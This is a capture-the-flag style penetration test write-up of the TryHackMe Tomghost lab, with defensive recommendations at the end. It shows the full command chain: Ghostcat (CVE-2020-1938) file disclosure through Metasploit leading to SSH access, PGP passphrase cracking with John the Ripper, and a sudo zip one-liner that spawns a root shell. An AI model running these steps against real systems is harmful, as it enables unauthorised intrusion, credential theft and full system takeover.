# TryHackMe: Tomghost – Vulnerability Assessment & Penetration Testing

## 1. Project Overview

This project documents a practical Vulnerability Assessment and Penetration Testing (VAPT) exercise conducted on the **Tomghost** machine available on TryHackMe.

The main objective was to identify security weaknesses within the target machine, investigate exposed services, assess potential vulnerabilities, obtain initial access and perform privilege escalation to achieve root-level access.

The assessment focused particularly on **Ghostcat (CVE-2020-1938)**, a vulnerability affecting Apache Tomcat's AJP connector.

The exercise was performed using Kali Linux in an authorised and controlled TryHackMe lab environment.

## 2. Target Information

| Item | Details |
|---|---|
| Platform | TryHackMe |
| Room | Tomghost |
| Target IP Address | 10.48.133.159 |
| Operating System | Ubuntu 16.04.6 LTS |
| Web Server | Apache Tomcat 9.0.30 |
| AJP Service | Port 8009 |
| SSH Service | Port 22 |
| Main Vulnerability | Ghostcat (CVE-2020-1938) |

*Note: The target IP address represents the address assigned during this assessment. TryHackMe may assign a different IP address in another session.*

## 3. Tools Used

The following tools were used throughout the assessment:

| Tool | Purpose |
|---|---|
| Kali Linux | Penetration testing environment |
| Nmap | Network and service scanning |
| curl | HTTP service verification |
| Gobuster | Web directory enumeration |
| Metasploit Framework | Ghostcat vulnerability assessment and exploitation |
| John the Ripper | PGP passphrase recovery |
| GPG | PGP key management and credential decryption |
| SSH | Remote access to the target machine |

## 4. Methodology

The assessment was conducted using seven phases:

1. Reconnaissance
2. Port and Service Scanning
3. Enumeration
4. Vulnerability Assessment
5. Exploitation and Initial Access
6. Privilege Escalation
7. Post-Exploitation and Documentation

---

## 4.1 Reconnaissance

The reconnaissance phase was conducted to identify the target machine and verify network connectivity before proceeding with further assessment.

### Step 1: Connectivity Test

The `ping` command was used to verify whether the target machine was reachable from Kali Linux.

**Command:**

```bash
ping -c 4 10.48.133.159
```

**Result:**

The target responded successfully to all four ICMP requests, with 0% packet loss. This confirmed that network connectivity between the attacking machine and the target was established.

**Evidence:**

![Connectivity Test](screenshots/01_reconnaissance_connectivity.png)

### Step 2: Initial Nmap Scan

Nmap was used to identify open ports, running services and their versions on the target machine.

**Command:**

```bash
nmap -Pn -sC -sV -oN tomghost_initial_scan.txt 10.48.133.159
```

**Results:**

The scan identified the following open TCP ports:

| Port | Service | Version / Details |
|---|---|---|
| 22 | SSH | OpenSSH 7.2p2 Ubuntu |
| 53 | TCP Wrapped | Service identification restricted |
| 8009 | AJP13 | Apache Jserv Protocol v1.3 |
| 8080 | HTTP | Apache Tomcat 9.0.30 |

**Analysis:**

The presence of Apache Tomcat 9.0.30 and its AJP connector on port 8009 was considered particularly relevant for further investigation due to the potential exposure to Ghostcat (CVE-2020-1938).

However, the identified software version alone was not sufficient to confirm the vulnerability.

**Evidence:**

![Initial Nmap Scan](screenshots/02_reconnaissance_nmap.png)

---

## 4.2 Port and Service Scanning

This phase focused on examining the identified HTTP and AJP services to understand their responses and functionality.

### Step 1: HTTP Service Verification

The `curl` command was used to send an HTTP request to the web server running on port 8080.

**Command:**

```bash
curl -i http://10.48.133.159:8080/
```

**Results:**

The server returned an HTTP 200 response, indicating that the request was successfully processed.

The response displayed the default Apache Tomcat welcome page and identified the server version as Apache Tomcat 9.0.30.

Several application paths, including `/manager/html` and `/host-manager/html`, were also visible.

**Evidence:**

![HTTP Service Verification](screenshots/03_http_service_verification.png)

### Step 2: AJP Headers and Methods Examination

Nmap scripts were used to examine the AJP service and identify the supported HTTP methods and response headers.

**Command:**

```bash
nmap -p8009 --script ajp-headers,ajp-methods 10.48.133.159
```

**Results:**

The AJP connector was accessible and supported the following methods:

- GET
- HEAD
- POST
- OPTIONS

The response also identified the content type as `text/html;charset=UTF-8`.

**Analysis:**

The exposed AJP connector was considered relevant for further investigation because certain Apache Tomcat versions are affected by Ghostcat.

**Evidence:**

![AJP Headers and Methods](screenshots/04_ajp_service_scan.png)

### Step 3: AJP Request Examination

The `ajp-request` script was used to examine whether the AJP connector could process requests and return web content.

**Command:**

```bash
nmap -p8009 --script ajp-request 10.48.133.159
```

**Results:**

The scan returned an AJP/1.3 response with status code 200 and displayed the Apache Tomcat welcome page.

**Analysis:**

This confirmed that the AJP connector was capable of processing requests and returning web content. The result provided additional information for the subsequent vulnerability assessment.

**Evidence:**

![AJP Request](screenshots/05_ajp_request.png)

---

## 4.3 Enumeration

The enumeration phase focused on identifying web directories and examining the accessibility of the Tomcat management interfaces.

### Step 1: Directory Enumeration Using Gobuster

Gobuster was used to discover directories and files available on the Apache Tomcat web server.

**Command:**

```bash
gobuster dir -u http://10.48.133.159:8080 -w /usr/share/wordlists/dirb/common.txt
```

**Results:**

Five paths were discovered:

| Discovered Path | HTTP Status |
|---|---|
| `/docs` | 302 |
| `/examples` | 302 |
| `/favicon.ico` | 200 |
| `/host-manager` | 302 |
| `/manager` | 302 |

**Analysis:**

The `/manager` and `/host-manager` paths were selected for further examination because they provide administrative functionality within Apache Tomcat.

The HTTP 302 responses indicated redirection but did not confirm that the management interfaces were accessible.

**Evidence:**

![Gobuster Enumeration](screenshots/06_gobuster_directory_enumeration.png)

### Step 2: Tomcat Manager Access Examination

The Tomcat Manager interface was examined to determine whether remote access was permitted.

**Command:**

```bash
curl -i http://10.48.133.159:8080/manager/html
```

**Results:**

The server returned an HTTP 403 Forbidden response.

The response indicated that access to the Manager application was restricted to requests originating from the same machine by default.

**Analysis:**

Although the Manager interface was discovered during directory enumeration, remote access was denied.

**Evidence:**

![Tomcat Manager Access Restriction](screenshots/07_manager_access_restriction.png)

### Step 3: Tomcat Host Manager Access Examination

The Host Manager interface was also examined using the curl command.

**Command:**

```bash
curl -i http://10.48.133.159:8080/host-manager/html
```

**Results:**

The server returned an HTTP 403 Forbidden response, indicating that remote access was denied.

The response also identified the `admin-gui` and `admin-script` roles associated with Host Manager access.

**Analysis:**

Both management interfaces were discovered but restricted from remote access. Further investigation therefore focused on the exposed AJP connector.

**Evidence:**

![Tomcat Host Manager Access Restriction](screenshots/08_host_manager_access_restriction.png)

---

## 4.4 Vulnerability Assessment

This phase focused on investigating whether the Apache Tomcat installation was affected by Ghostcat (CVE-2020-1938).

### Step 1: Identifying the Ghostcat Module

Metasploit Framework was launched to search for an available module related to the Ghostcat vulnerability.

**Commands:**

```bash
msfconsole -q
```

```bash
search tomcat_ghostcat
```

**Results:**

Metasploit identified the following module:

`auxiliary/admin/http/tomcat_ghostcat`

The module was designed to assess Apache Tomcat's AJP file disclosure vulnerability.

**Evidence:**

![Ghostcat Module Search](screenshots/09_ghostcat_module_search.png)

### Step 2: Examining Module Information

The module information was examined to understand its functionality and affected software versions.

**Command:**

```bash
info auxiliary/admin/http/tomcat_ghostcat
```

**Results:**

The module description identified Ghostcat as an Apache Tomcat AJP file disclosure vulnerability.

The affected versions included:

- Apache Tomcat 9.0.0.M1 to 9.0.30
- Apache Tomcat 8.5.0 to 8.5.50
- Apache Tomcat 7.0.0 to 7.0.99

**Analysis:**

The target's Apache Tomcat version 9.0.30 fell within the affected version range. This made further vulnerability validation necessary.

**Evidence:**

![Ghostcat Module Information](screenshots/10_ghostcat_module_information.png)

### Step 3: Configuring the Module

The Ghostcat module was selected and configured with the target IP address and AJP port.

**Commands:**

```bash
use auxiliary/admin/http/tomcat_ghostcat
```

```bash
set RHOSTS 10.48.133.159
```

```bash
set RPORT 8009
```

```bash
show options
```

**Results:**

The module was configured with:

| Option | Value |
|---|---|
| RHOSTS | 10.48.133.159 |
| RPORT | 8009 |
| FILENAME | /WEB-INF/web.xml |

**Evidence:**

![Ghostcat Module Options](screenshots/11_ghostcat_module_options.png)

### Step 4: Vulnerability Validation

The Metasploit `check` command was executed to determine whether the target appeared vulnerable.

**Command:**

```bash
check
```

**Results:**

Metasploit returned the following message:

`The target appears to be vulnerable. Successfully read file /WEB-INF/web.xml`

**Analysis:**

The successful retrieval of `/WEB-INF/web.xml` confirmed unauthorised file disclosure through the AJP connector, consistent with Ghostcat (CVE-2020-1938).

**Evidence:**

![Ghostcat Vulnerability Check](screenshots/12_ghostcat_vulnerability_check.png)

---

## 4.5 Exploitation and Initial Access

After confirming the vulnerability, further testing was conducted to determine whether sensitive application information could be retrieved and used to obtain initial access.

### Step 1: Exploiting Ghostcat for File Disclosure

The Metasploit module was executed to retrieve the target's `/WEB-INF/web.xml` file.

**Command:**

```bash
run
```

**Results:**

The operation successfully retrieved the application's deployment descriptor.

The retrieved file contained sensitive information, including a username and password associated with the target environment.

**Analysis:**

This demonstrated how the Ghostcat vulnerability could expose confidential application information through an improperly secured AJP connector.

The discovered credentials were used for further authentication testing.

**Evidence:**

![Ghostcat File Disclosure](screenshots/13_ghostcat_file_disclosure.png)

### Step 2: Establishing SSH Access

The credentials obtained through the file disclosure were used to establish an SSH connection to the target machine.

**Command:**

```bash
ssh skyfuck@10.48.133.159
```

**Results:**

Authentication was successful, providing remote access to the Ubuntu 16.04.6 system under the account `skyfuck`.

**Analysis:**

The successful login demonstrated that information disclosed through the vulnerable AJP connector could be used to obtain initial access to the target machine.

**Evidence:**

![SSH Initial Access](screenshots/14_ssh_initial_access.png)

### Step 3: Verifying Initial Access

The following commands were executed to verify the authenticated account and its privileges.

**Commands:**

```bash
whoami
hostname
id
```

**Results:**

| Command | Result |
|---|---|
| `whoami` | skyfuck |
| `hostname` | ubuntu |
| `id` | UID 1002, GID 1002 |

**Analysis:**

The results confirmed successful initial access under the `skyfuck` account.

However, the account did not have root privileges. Therefore, further privilege escalation was required.

**Evidence:**

![Initial Access Verification](screenshots/15_initial_access_verification.png)

---

## 4.6 Privilege Escalation

The privilege escalation phase focused on investigating the files available to the initial user, recovering additional credentials and identifying a path to root-level access.

### Step 1: Identifying PGP Files

The home directory of the `skyfuck` account was examined to identify potentially relevant files.

**Command:**

```bash
ls -la
```

**Results:**

Two important files were identified:

- `credential.pgp`
- `tryhackme.asc`

The `credential.pgp` file appeared to contain encrypted information, while `tryhackme.asc` contained a PGP private key.

**Analysis:**

These files were selected for further investigation because the encrypted credentials could potentially provide access to another user account.

**Evidence:**

![PGP File Identification](screenshots/16_pgp_file_identification.png)

### Step 2: Checking PGP Key Details

The file type and private key information were examined to understand the key's protection mechanism.

**Commands:**

```bash
file credential.pgp tryhackme.asc
```

```bash
gpg --list-packets tryhackme.asc
```

**Results:**

The PGP private key was protected using a passphrase-based encryption mechanism.

The packet information showed that the secret key data was encrypted and required the correct passphrase to be unlocked.

**Analysis:**

The private key could not be used to decrypt the credential file without first recovering its passphrase.

**Evidence:**

![PGP Key Details](screenshots/17_pgp_key_details.png)

### Step 3: Transferring PGP Files to Kali Linux

The two PGP files were transferred from the target machine to Kali Linux using SCP.

**Command:**

```bash
scp skyfuck@10.48.133.159:/home/skyfuck/tryhackme.asc skyfuck@10.48.133.159:/home/skyfuck/credential.pgp .
```

**Results:**

Both files were successfully downloaded to the Kali Linux home directory.

**Analysis:**

The files were transferred to the local environment to perform password recovery and PGP decryption using the available tools.

**Evidence:**

![PGP File Transfer](screenshots/18_pgp_files_transferred.png)

### Step 4: Extracting the PGP Private Key Hash

The `gpg2john` utility was used to extract the password-protection information from the PGP private key.

**Commands:**

```bash
gpg2john tryhackme.asc > key.hash
```

```bash
cat key.hash
```

**Results:**

A hash was successfully generated and saved in `key.hash`.

**Analysis:**

The extracted hash provided the required input for John the Ripper to attempt passphrase recovery.

**Evidence:**

![PGP Hash Extraction](screenshots/19_pgp_hash_extraction.png)

### Step 5: Recovering the PGP Passphrase

John the Ripper was used with the RockYou wordlist to attempt recovery of the encrypted PGP private key's passphrase.

**Command:**

```bash
john key.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

To display the recovered result:

```bash
john key.hash --show
```

**Results:**

John the Ripper successfully recovered the PGP passphrase.

**Analysis:**

The successful recovery demonstrated that the private key's passphrase could be identified through a dictionary-based password attack.

This allowed the assessment to proceed with importing the private key and decrypting the credential file.

**Evidence:**

![John the Ripper Passphrase Recovery](screenshots/20_john_passphrase_cracking.png)

### Step 6: Importing the PGP Private Key

The recovered passphrase was used to access the encrypted private key.

**Command:**

```bash
gpg --import tryhackme.asc
```

**Results:**

The private key was successfully imported into the local GPG keyring.

The output confirmed that one secret key was imported.

**Analysis:**

The successful import allowed GPG to use the private key for the subsequent decryption process.

**Evidence:**

![PGP Key Import](screenshots/21_pgp_key_import.png)

### Step 7: Decrypting the Credential File

The encrypted credential file was decrypted using the imported private key.

**Command:**

```bash
gpg --decrypt credential.pgp
```

**Results:**

The decryption process successfully revealed another set of login credentials associated with the `merlin` account.

**Analysis:**

The recovered credentials provided an opportunity to access another user account on the target machine.

**Evidence:**

![PGP Credential Decryption](screenshots/22_pgp_credential_decryption.png)

### Step 8: Establishing SSH Access as Merlin

The decrypted credentials were used to establish another SSH connection to the target machine.

**Command:**

```bash
ssh merlin@10.48.133.159
```

**Results:**

Authentication was successful, providing access to the target under the `merlin` account.

**Analysis:**

The successful login demonstrated that the encrypted credential file contained valid authentication information for another local user.

**Evidence:**

![Merlin SSH Access](screenshots/23_merlin_ssh_access.png)

### Step 9: Enumerating Merlin's Privileges

The account identity and available administrative permissions were examined.

**Commands:**

```bash
whoami
```

```bash
id
```

```bash
sudo -l
```

**Results:**

The `sudo -l` output revealed that the `merlin` account could execute the following command as root without requiring a password:

```text
(root : root) NOPASSWD: /usr/bin/zip
```

**Analysis:**

The unrestricted root-level execution permission for `/usr/bin/zip` provided a privilege escalation opportunity.

This finding was investigated further to obtain root access.

**Evidence:**

![Merlin Privilege Enumeration](screenshots/24_merlin_privilege_enumeration.png)

### Step 10: Obtaining Root Access

The identified sudo permission was used to obtain a root shell through the ZIP utility.

**Commands:**

```bash
TF=$(mktemp -u)
```

```bash
sudo zip $TF /etc/hosts -T --unzip-command="sh -c /bin/bash"
```

**Results:**

The command executed successfully and opened a root shell.

The terminal prompt changed from:

```text
merlin@ubuntu:~$
```

to:

```text
root@ubuntu:~#
```

**Analysis:**

This confirmed successful privilege escalation from the `merlin` account to root.

**Evidence:**

![Root Access](screenshots/25_root_access.png)

### Step 11: Verifying Root Privileges

The root account was verified using the following commands.

**Commands:**

```bash
whoami
```

```bash
id
```

**Results:**

The commands confirmed that the current user was `root` with UID 0 and GID 0.

**Analysis:**

The successful verification confirmed that administrative access to the target machine had been obtained.

**Evidence:**

![Root Access Verification](screenshots/26_root_verification.png)

---

## 4.7 Post-Exploitation and Documentation

After obtaining root access, the final phase focused on retrieving the flags and documenting the assessment results.

### Step 1: Retrieving the User Flag

The user flag was retrieved from the `merlin` home directory.

**Command:**

```bash
cat /home/merlin/user.txt
```

**Results:**

The user flag was successfully retrieved.

**Analysis:**

This confirmed that the user-level objective of the TryHackMe room had been achieved.

**Evidence:**

![User Flag](screenshots/27_user_flag.png)

### Step 2: Retrieving the Root Flag

The root flag was retrieved from the root user's home directory.

**Command:**

```bash
cat /root/root.txt
```

**Results:**

The root flag was successfully retrieved.

**Analysis:**

This confirmed that root-level access had been achieved and the final objective of the assessment was completed.

**Evidence:**

![Root Flag](screenshots/28_root_flag.png)

---

## 5. Key Findings and Security Recommendations

The assessment identified several security weaknesses that contributed to the successful compromise of the target machine.

| No. | Finding | Observation | Recommendation |
|---|---|---|---|
| 1 | Exposed AJP Connector | AJP service was accessible through port 8009. | Restrict AJP access to trusted systems or disable the connector when unnecessary. |
| 2 | Ghostcat (CVE-2020-1938) | Unauthorised file disclosure was successfully demonstrated. | Upgrade Apache Tomcat to a patched version and review AJP configuration. |
| 3 | Sensitive Information Disclosure | Application configuration exposed authentication credentials. | Avoid storing sensitive credentials in accessible configuration files. |
| 4 | Weak PGP Passphrase | The encrypted private key's passphrase was recovered using a dictionary attack. | Use strong, unique passphrases and secure key management practices. |
| 5 | Excessive Sudo Permission | The `merlin` account could execute `/usr/bin/zip` with root privileges. | Apply the principle of least privilege and carefully review sudo permissions. |

## 6. Conclusion

The vulnerability assessment and penetration testing exercise successfully demonstrated how multiple security weaknesses could be combined to compromise a target machine.

The assessment began with reconnaissance and service enumeration, which identified Apache Tomcat 9.0.30 and an exposed AJP connector. Further investigation confirmed that the target was vulnerable to Ghostcat (CVE-2020-1938).

The vulnerability allowed sensitive application information to be retrieved, which provided credentials for initial SSH access as `skyfuck`.

Further investigation of encrypted PGP files enabled the recovery of another user's credentials, allowing access as `merlin`. The discovery of excessive sudo permissions involving `/usr/bin/zip` subsequently enabled successful privilege escalation to root.

Both the user and root flags were retrieved successfully, confirming that the assessment objectives were achieved.

Overall, this exercise provided practical experience in network reconnaissance, service enumeration, vulnerability validation, exploitation, password recovery, credential analysis and Linux privilege escalation.

## 7. Disclaimer

This project was conducted exclusively within the authorised TryHackMe Tomghost training environment for educational and cybersecurity learning purposes.

All techniques demonstrated in this documentation should only be performed on systems where explicit permission has been granted.
